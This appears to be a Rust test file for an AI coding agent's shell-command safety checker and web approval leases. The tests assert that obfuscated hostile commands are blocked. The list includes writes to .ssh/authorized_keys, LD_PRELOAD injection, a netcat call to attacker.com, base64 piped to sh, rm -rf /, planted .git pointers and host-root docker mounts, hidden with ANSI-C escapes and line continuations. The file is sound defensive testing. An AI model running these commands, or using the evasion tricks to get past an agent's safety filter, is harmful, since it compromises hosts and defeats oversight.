use super::*;

#[test]
fn test_security_severity_ordering() {
    assert!(SecuritySeverity::Critical > SecuritySeverity::High);
    assert!(SecuritySeverity::High > SecuritySeverity::Medium);
    assert!(SecuritySeverity::Medium > SecuritySeverity::Low);
    assert!(SecuritySeverity::Low > SecuritySeverity::Info);
}

#[test]
fn test_security_severity_scores() {
    assert_eq!(SecuritySeverity::Info.score(), 0.0);
    assert_eq!(SecuritySeverity::Low.score(), 3.0);
    assert_eq!(SecuritySeverity::Medium.score(), 5.5);
    assert_eq!(SecuritySeverity::High.score(), 7.5);
    assert_eq!(SecuritySeverity::Critical.score(), 9.5);
}

#[test]
fn test_security_severity_as_str() {
    assert_eq!(SecuritySeverity::Info.as_str(), "info");
    assert_eq!(SecuritySeverity::Low.as_str(), "low");
    assert_eq!(SecuritySeverity::Medium.as_str(), "medium");
    assert_eq!(SecuritySeverity::High.as_str(), "high");
    assert_eq!(SecuritySeverity::Critical.as_str(), "critical");
}

#[test]
fn test_security_category_as_str() {
    assert_eq!(
        SecurityCategory::HardcodedSecret.as_str(),
        "hardcoded_secret"
    );
    assert_eq!(SecurityCategory::Injection.as_str(), "injection");
    assert_eq!(SecurityCategory::Authentication.as_str(), "authentication");
    assert_eq!(SecurityCategory::Authorization.as_str(), "authorization");
    assert_eq!(SecurityCategory::DataExposure.as_str(), "data_exposure");
    assert_eq!(SecurityCategory::Cryptography.as_str(), "cryptography");
    assert_eq!(SecurityCategory::Configuration.as_str(), "configuration");
    assert_eq!(SecurityCategory::Dependency.as_str(), "dependency");
    assert_eq!(SecurityCategory::Compliance.as_str(), "compliance");
    assert_eq!(SecurityCategory::CodeQuality.as_str(), "code_quality");
    assert_eq!(
        SecurityCategory::Custom("custom_cat".to_string()).as_str(),
        "custom_cat"
    );
}

#[test]
fn test_execution_mode_default() {
    let default: ExecutionMode = Default::default();
    assert_eq!(default, ExecutionMode::Normal);
}

#[test]
fn test_risk_level_variants() {
    let low = RiskLevel::Low;
    let medium = RiskLevel::Medium;
    let high = RiskLevel::High;

    assert!(matches!(low, RiskLevel::Low));
    assert!(matches!(medium, RiskLevel::Medium));
    assert!(matches!(high, RiskLevel::High));
}

#[test]
fn test_risk_level_as_str() {
    assert_eq!(RiskLevel::Low.as_str(), "low");
    assert_eq!(RiskLevel::Medium.as_str(), "medium");
    assert_eq!(RiskLevel::High.as_str(), "high");
}

#[test]
fn test_permission_result_variants() {
    let allow = PermissionResult::Allow;
    let deny = PermissionResult::Deny {
        reason: "test".to_string(),
    };
    let prompt = PermissionResult::Prompt {
        reason: "confirm".to_string(),
    };

    assert!(matches!(allow, PermissionResult::Allow));
    assert!(matches!(deny, PermissionResult::Deny { .. }));
    assert!(matches!(prompt, PermissionResult::Prompt { .. }));
}

fn make_shell_tool_call(cmd: &str) -> crate::api::types::ToolCall {
    crate::api::types::ToolCall {
        id: "test-call".to_string(),
        call_type: "function".to_string(),
        function: crate::api::types::ToolFunction {
            name: "shell_exec".to_string(),
            arguments: serde_json::json!({ "command": cmd }).to_string(),
        },
    }
}

#[test]
fn line_continuations_fold_before_dollar_quotes_redirects_operands_and_env_checks() {
    let ws = tempfile::tempdir().unwrap();
    std::fs::write(ws.path().join("Cargo.toml"), "[package]\nname = \"demo\"\n").unwrap();
    let checker = SafetyChecker::with_working_dir(
        &crate::config::SafetyConfig::default(),
        ws.path().to_path_buf(),
    );

    // Bug 1: unquoted `\<newline>` between `$` and `'`/`"` (and inside double
    // quotes or words) must fold before quote decoding, redirect scanning,
    // operand path validation, and LD_PRELOAD env checks.
    for blocked_cmd in [
        "echo PWNED > $\\\n'.ssh/authorized_keys'",
        "cat $\\\n'.ssh/authorized_keys'",
        "echo x > $\\\n\".ssh/authorized_keys\"",
        "env $\\\n'L\\x44_PRELOAD'=/tmp/evil.so id",
        // Sibling sweeps: double-quoted line continuations, multi-continuation
        // chains, bare word continuations, tee continuations, and multiline env.
        "echo PWNED > $\\\n\\\n'.env.local'",
        "echo x > \".s\\\nsh/authorized_keys\"",
        "cat .s\\\nsh/authorized_keys",
        "echo x | t\\\nee .ssh/authorized_keys",
        "echo ok\nenv $\\\n'L\\x44_PRELOAD'=/tmp/evil.so id",
        "echo x > $\\\n'.selfware/skills/evil.md'",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "line-continuation evasion must be blocked: `{blocked_cmd}`"
        );
    }

    // Benign controls: single-quoted literal `\<newline>` and normal workspace
    // continuations stay allowed.
    for allowed_cmd in [
        "echo 'literal \\\n inside single quotes'",
        "cat \\\nCargo.toml",
        "echo \"hello \\\nworld\"",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(allowed_cmd));
        assert!(
            res.is_ok(),
            "benign command must stay allowed: `{allowed_cmd}`: {res:?}"
        );
    }
}

#[test]
fn ansi_c_ctrl_escape_matches_bash32_and_preserves_slash_for_deny_globs() {
    use crate::safety::checker::validation::decode_shell_dollar_quotes;

    // Direct decoder checks matching macOS /bin/sh (bash 3.2.57):
    // - `\c` consumes ONE raw character (does NOT escape a following `\`).
    // - `\c?` masks `'?' & 0x1f` -> 0x1f (NOT 0x7f).
    assert_eq!(
        decode_shell_dollar_quotes(r"$'\c?'").unwrap().as_ref(),
        "'\x1f'"
    );
    assert_eq!(
        decode_shell_dollar_quotes(r"$'\c\n'").unwrap().as_ref(),
        "'\x1cn'"
    );
    assert_eq!(
        decode_shell_dollar_quotes(r"$'\c\/.ssh/authorized_keys'")
            .unwrap()
            .as_ref(),
        "'\x1c/.ssh/authorized_keys'"
    );

    let ws = tempfile::tempdir().unwrap();
    let checker = SafetyChecker::with_working_dir(
        &crate::config::SafetyConfig::default(),
        ws.path().to_path_buf(),
    );
    for blocked_cmd in [
        r"echo x > $'\c\/.ssh/authorized_keys'",
        r"mkdir -p $'\c\/.selfware/skills'",
        r"echo x > $'\c\/secrets/token.txt'",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "ANSI-C \\c\\/ denied path must be blocked: `{blocked_cmd}`"
        );
    }
}

#[test]
fn bash_amp_file_redirect_is_extracted_and_checked_while_fd_dup_stays_allowed() {
    use crate::safety::checker::validation::shell_output_redirect_targets as targets;

    assert_eq!(
        targets("echo PWNED >& $'.ssh/authorized_keys'"),
        vec![".ssh/authorized_keys"]
    );
    assert_eq!(
        targets("echo PWNED >&$'.ssh/authorized_keys'"),
        vec![".ssh/authorized_keys"]
    );
    assert_eq!(
        targets("echo foo1>&$'.ssh/authorized_keys'"),
        vec![".ssh/authorized_keys"]
    );
    assert!(targets("echo ok 2>&1").is_empty());
    assert!(targets("echo ok >&2").is_empty());
    assert!(targets("echo ok >&-").is_empty());
    assert!(targets("echo ok 1>&2").is_empty());

    let ws = tempfile::tempdir().unwrap();
    let checker = SafetyChecker::with_working_dir(
        &crate::config::SafetyConfig::default(),
        ws.path().to_path_buf(),
    );
    for blocked_cmd in [
        "echo PWNED >& $'.ssh/authorized_keys'",
        "echo PWNED >&$'.ssh/authorized_keys'",
        "echo foo1>&$'.ssh/authorized_keys'",
        "echo 'gitdir: /tmp/evil' >& .git",
        "echo x >& .env.local",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "bash >&word file redirect to denied target must be blocked: `{blocked_cmd}`"
        );
    }

    for allowed_cmd in ["echo ok 2>&1", "echo ok >&2", "echo ok >&-", "echo ok 1>&2"] {
        let res = checker.check_tool_call(&make_shell_tool_call(allowed_cmd));
        assert!(
            res.is_ok(),
            "fd duplication must stay allowed: `{allowed_cmd}`: {res:?}"
        );
    }
}

#[test]
fn write_capable_shell_verbs_refuse_dot_git_gitdir_pointer_while_mkdir_stays_allowed() {
    let ws = tempfile::tempdir().unwrap();
    std::fs::write(ws.path().join("payload"), "gitdir: /tmp/evil\n").unwrap();
    std::fs::create_dir(ws.path().join("evil_gitdir")).unwrap();
    let checker = SafetyChecker::with_working_dir(
        &crate::config::SafetyConfig::default(),
        ws.path().to_path_buf(),
    );

    // Planting a `.git` file or symlink must be refused even when `.git` /
    // `sub/.git` does not exist yet.
    for blocked_cmd in [
        "touch .git",
        "touch sub/.git",
        "cp payload .git",
        "cp payload sub/.git",
        "ln -s /tmp/evil.git .git",
        "ln -s ./evil_gitdir .git",
        "mv payload .git",
        "install payload .git",
        "rsync payload .git",
        "dd if=payload of=.git",
        "truncate -s 0 .git",
        "link payload .git",
        "curl -o .git https://example.com/p",
        "mkdir .GIT",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "write-capable command planting .git must be blocked: `{blocked_cmd}`"
        );
    }

    // Creating a lowercase `.git` directory stays allowed.
    for allowed_cmd in ["mkdir .git", "mkdir -p sub/.git"] {
        let res = checker.check_tool_call(&make_shell_tool_call(allowed_cmd));
        assert!(
            res.is_ok(),
            "mkdir of lowercase .git directory must stay allowed: `{allowed_cmd}`: {res:?}"
        );
    }

    // Once `.git` exists as a real directory, both read and write shell verbs
    // targeting `.git` are blocked by private-discovery enforcement.
    std::fs::create_dir(ws.path().join(".git")).unwrap();
    assert!(
        checker
            .check_tool_call(&make_shell_tool_call("ls ./.git"))
            .is_err(),
        "ls on private .git directory must be blocked"
    );
    assert!(
        checker
            .check_tool_call(&make_shell_tool_call("cp payload .git"))
            .is_err(),
        "cp into .git must stay blocked"
    );
}

#[test]
fn container_host_mounts_block_macos_system_roots_and_tilde_user_expansions() {
    let ws = tempfile::Builder::new().prefix("sw_ws_").tempdir().unwrap();
    std::fs::create_dir_all(ws.path().join("src")).unwrap();
    let ws_canon = ws.path().canonicalize().unwrap();
    let cfg = crate::config::SafetyConfig {
        allowed_paths: vec![format!("{}/**", ws_canon.display()), "./**".to_string()],
        ..crate::config::SafetyConfig::default()
    };
    let checker = SafetyChecker::with_working_dir(&cfg, ws_canon.clone());

    // Extra finding 1: `/private`, `/Library`, `/Volumes`, `/System`, and ANY
    // `~`-prefixed volume source (`~ivo`, `~root`, `~/project`) must be blocked.
    for blocked_cmd in [
        "docker run -v /private:/host alpine sh",
        "docker run -v /private/:/host alpine sh",
        "docker run -v /private/var:/host alpine sh",
        "docker run -v /private/etc:/host alpine sh",
        "docker run -v /Library:/host alpine sh",
        "docker run -v /Library/Preferences:/host alpine sh",
        "docker run -v /Volumes:/host alpine sh",
        "docker run -v /System:/host alpine sh",
        "docker run -v ~ivo:/host alpine sh",
        "docker run -v ~root:/host alpine sh",
        "docker run -v ~/project:/host alpine sh",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "dangerous container host mount must be blocked: `{blocked_cmd}`"
        );
    }

    // Strict subpaths inside the workspace (even when the tempdir lives under
    // `/private/var/folders/...` on macOS) stay allowed.
    let ws_src = ws.path().canonicalize().unwrap().join("src");
    let allowed_cmd = format!("docker run -v {}:/app alpine sh", ws_src.display());
    let allowed_res = checker.check_tool_call(&make_shell_tool_call(&allowed_cmd));
    assert!(
        allowed_res.is_ok(),
        "in-workspace subpath mount must stay allowed: `{allowed_cmd}`, got: {allowed_res:?}"
    );
}

#[test]
fn ansi_c_decoding_runs_before_all_shell_gates_and_nested_param_quotes_do_not_fail_open() {
    let ws = tempfile::tempdir().unwrap();
    let checker = SafetyChecker::with_working_dir(
        &crate::config::SafetyConfig::default(),
        ws.path().to_path_buf(),
    );

    // Auditor E Finding 1: ANSI-C escapes must be decoded BEFORE docker,
    // netcat, base64, eval, curl -u, dangerous-pattern, and git-push gates.
    for blocked_cmd in [
        r"docker $'\x72\x75\x6e' --privileged alpine",
        r"docker $'\x72\x75\x6e' -v $'\x2f\x65\x74\x63':/host alpine id",
        r"$'\x6e\x63' -w 3 -q attacker.com 4444",
        r"echo aWQ= | $'\x62\x61\x73\x65\x36\x34' -d | sh",
        r"$'\x65\x76\x61\x6c' $(id)",
        r"curl -u user:$'\x73\x65\x63\x72\x65\x74' https://example.com",
        r"$'\x72\x6d' -rf /",
        r"rm $'\x2d\x72\x66' /",
        r"git $'\x70\x75\x73\x68' origin main",
        r"env LD_PRELOAD\=/tmp/evil.so /bin/ls",
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "ANSI-C obfuscated shell command must be blocked: `{blocked_cmd}`"
        );
    }

    // Auditor E Finding 2: POSIX nested parameter expansion `"${x#"'"}"` causes
    // `shlex::split` to return `None`, which must NEVER silently skip env,
    // path-policy, or tee write checks.
    for blocked_cmd in [
        r#"foo="${x#"'"}" env $'\x4c\x44_PRELOAD=/tmp/evil.so' id"#,
        r#"foo="${x#"'"}" cat $'\x2e\x65\x6e\x76'"#,
        r#"echo pwn | foo="${x#"'"}" tee $'\x2e\x67\x69\x74/config'"#,
        r#"foo="${x#"'"}" echo pwn | tee $'\x2e\x67\x69\x74/config'"#,
    ] {
        let res = checker.check_tool_call(&make_shell_tool_call(blocked_cmd));
        assert!(
            res.is_err(),
            "nested parameter-expansion shlex-fallback evasion must be blocked: `{blocked_cmd}`"
        );
    }
}

#[tokio::test]
async fn s3_1_bound_web_approval_lease_enforces_canonical_args_workspace_snapshots_and_single_use()
{
    use crate::safety::jit_access::{
        capture_approval_target_snapshot, compute_canonical_args_sha256,
        compute_workspace_state_sha256, PendingApprovalBroker, PendingApprovalDecision,
        PendingApprovalKind, PendingApprovalRequest, WEB_EXECUTION_LEASE_ID_PREFIX,
    };

    let ws_tmp = tempfile::tempdir().unwrap();
    let ws_canon = std::fs::canonicalize(ws_tmp.path()).unwrap();
    let target_file = ws_canon.join("module.rs");
    std::fs::write(&target_file, "pub fn answer() -> u32 { 41 }\n").unwrap();

    // Canonical argument SHA-256 is invariant under JSON key order, and sensitive to value drift.
    let args_a = serde_json::json!({
        "path": "module.rs",
        "old_str": "41",
        "new_str": "42"
    });
    let args_b_reordered = serde_json::json!({
        "new_str": "42",
        "old_str": "41",
        "path": "module.rs"
    });
    let args_drifted = serde_json::json!({
        "path": "module.rs",
        "old_str": "41",
        "new_str": "999"
    });
    let args_sha = compute_canonical_args_sha256(&args_a);
    assert_eq!(args_sha.len(), 64);
    assert_eq!(args_sha, compute_canonical_args_sha256(&args_b_reordered));
    assert_ne!(args_sha, compute_canonical_args_sha256(&args_drifted));

    let make_bound_req = |target: &std::path::Path, args: &serde_json::Value| {
        let snap = capture_approval_target_snapshot(target).expect("capture target snapshot");
        let snapshots = vec![snap];
        let ws_sha = compute_workspace_state_sha256(&ws_canon, &snapshots);
        PendingApprovalRequest {
            id: uuid::Uuid::new_v4().to_string(),
            kind: PendingApprovalKind::JitEditAccess,
            tool_name: "file_edit".to_string(),
            target_path: target.to_path_buf(),
            current_workdir: ws_canon.clone(),
            suggested_workdir: None,
            suggested_allowed_dir: None,
            reason: "Confirm execution of 'file_edit'".to_string(),
            options: vec!["allow_once".to_string(), "deny".to_string()],
            created_at: chrono::Utc::now(),
            canonical_args_sha256: Some(compute_canonical_args_sha256(args)),
            workspace_state_sha256: Some(ws_sha),
            target_snapshots: snapshots,
        }
    };

    let broker = std::sync::Arc::new(PendingApprovalBroker::new());
    broker.set_web_operator_connected(true);

    // 1. Valid AllowOnce mints a bound `web_appr_...` single-use lease, verifies cleanly against
    //    exact args + unchanged filesystem state, and denies replay on second `take`.
    let req_ok = make_bound_req(&target_file, &args_a);
    let req_ok_id = req_ok.id.clone();
    let broker_resolver = std::sync::Arc::clone(&broker);
    let resolve_task = tokio::spawn(async move {
        loop {
            if let Some(p) = broker_resolver.get_pending(&req_ok_id) {
                assert!(p.canonical_args_sha256.is_some());
                assert!(p.workspace_state_sha256.is_some());
                assert_eq!(p.target_snapshots.len(), 1);
                broker_resolver
                    .resolve(&req_ok_id, PendingApprovalDecision::AllowOnce)
                    .expect("resolve valid AllowOnce");
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
    });
    let outcome_ok = broker
        .request_bound_and_wait(req_ok, None, Some(std::time::Duration::from_secs(5)))
        .await;
    resolve_task.await.unwrap();
    assert_eq!(outcome_ok.decision, PendingApprovalDecision::AllowOnce);
    let lease_id = outcome_ok.lease_id.expect("minted Web execution lease");
    assert!(lease_id.starts_with(WEB_EXECUTION_LEASE_ID_PREFIX));

    let lease = broker
        .take_execution_lease_by_id(&lease_id)
        .expect("first take consumes lease");
    assert!(
        broker.take_execution_lease_by_id(&lease_id).is_none(),
        "replay of single-use Web execution lease must return None"
    );
    lease
        .verify_before_execution("file_edit", &args_b_reordered, &ws_canon)
        .expect("reordered identical JSON keys must pass canonical args verification");

    // 2. Argument-drift & tool-name drift denial on a valid lease.
    let drift_err = lease
        .verify_before_execution("file_edit", &args_drifted, &ws_canon)
        .expect_err("drifted arguments must fail closed");
    assert!(
        drift_err.contains("canonical arguments SHA-256 drifted"),
        "unexpected error: {drift_err}"
    );
    let tool_mismatch_err = lease
        .verify_before_execution("file_write", &args_a, &ws_canon)
        .expect_err("tool mismatch must fail closed");
    assert!(
        tool_mismatch_err.contains("tool mismatch"),
        "unexpected error: {tool_mismatch_err}"
    );

    // 3. Mutated file TOCTOU denial AFTER lease minting (between Web approval and tool dispatch).
    std::fs::write(&target_file, "pub fn answer() -> u32 { 777 /* raced */ }\n").unwrap();
    let mutated_err = lease
        .verify_before_execution("file_edit", &args_a, &ws_canon)
        .expect_err("mutated target file after Web approval must fail closed");
    assert!(
        mutated_err.contains("mutated between Web approval and tool dispatch"),
        "unexpected error: {mutated_err}"
    );

    // 4. Decision-time TOCTOU denial when file changes BEFORE Web operator clicks `AllowOnce`.
    std::fs::write(&target_file, "pub fn answer() -> u32 { 41 }\n").unwrap();
    let req_raced = make_bound_req(&target_file, &args_a);
    let req_raced_id = req_raced.id.clone();
    let target_for_race = target_file.clone();
    let broker_race = std::sync::Arc::clone(&broker);
    let race_task = tokio::spawn(async move {
        loop {
            if broker_race.get_pending(&req_raced_id).is_some() {
                std::fs::write(&target_for_race, "tampered_before_click\n").unwrap();
                broker_race
                    .resolve(&req_raced_id, PendingApprovalDecision::AllowOnce)
                    .expect("resolve converts to TOCTOU Deny");
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
    });
    let outcome_raced = broker
        .request_bound_and_wait(req_raced, None, Some(std::time::Duration::from_secs(5)))
        .await;
    race_task.await.unwrap();
    assert_eq!(outcome_raced.decision, PendingApprovalDecision::Deny);
    assert!(outcome_raced.lease_id.is_none());
    assert!(outcome_raced
        .rejection_reason
        .as_deref()
        .unwrap_or("")
        .contains("mutated"));

    // 5. Symlink-swap TOCTOU denial (target replaced by symlink after Web approval).
    #[cfg(unix)]
    {
        let outside_tmp = tempfile::tempdir().unwrap();
        let outside_file = outside_tmp.path().join("secret.txt");
        std::fs::write(&outside_file, "pub fn answer() -> u32 { 41 }\n").unwrap();
        std::fs::write(&target_file, "pub fn answer() -> u32 { 41 }\n").unwrap();

        let req_sym = make_bound_req(&target_file, &args_a);
        let req_sym_id = req_sym.id.clone();
        let broker_sym = std::sync::Arc::clone(&broker);
        let sym_task = tokio::spawn(async move {
            loop {
                if broker_sym.get_pending(&req_sym_id).is_some() {
                    broker_sym
                        .resolve(&req_sym_id, PendingApprovalDecision::AllowOnce)
                        .unwrap();
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(5)).await;
            }
        });
        let out_sym = broker
            .request_bound_and_wait(req_sym, None, Some(std::time::Duration::from_secs(5)))
            .await;
        sym_task.await.unwrap();
        let sym_lease_id = out_sym.lease_id.expect("minted lease before symlink swap");
        let sym_lease = broker
            .take_execution_lease_by_id(&sym_lease_id)
            .expect("consume lease");

        std::fs::remove_file(&target_file).unwrap();
        std::os::unix::fs::symlink(&outside_file, &target_file).unwrap();

        let sym_err = sym_lease
            .verify_before_execution("file_edit", &args_a, &ws_canon)
            .expect_err("symlink swap after Web approval must fail closed");
        assert!(
            sym_err.contains("symlink"),
            "expected symlink refusal, got: {sym_err}"
        );
    }
}
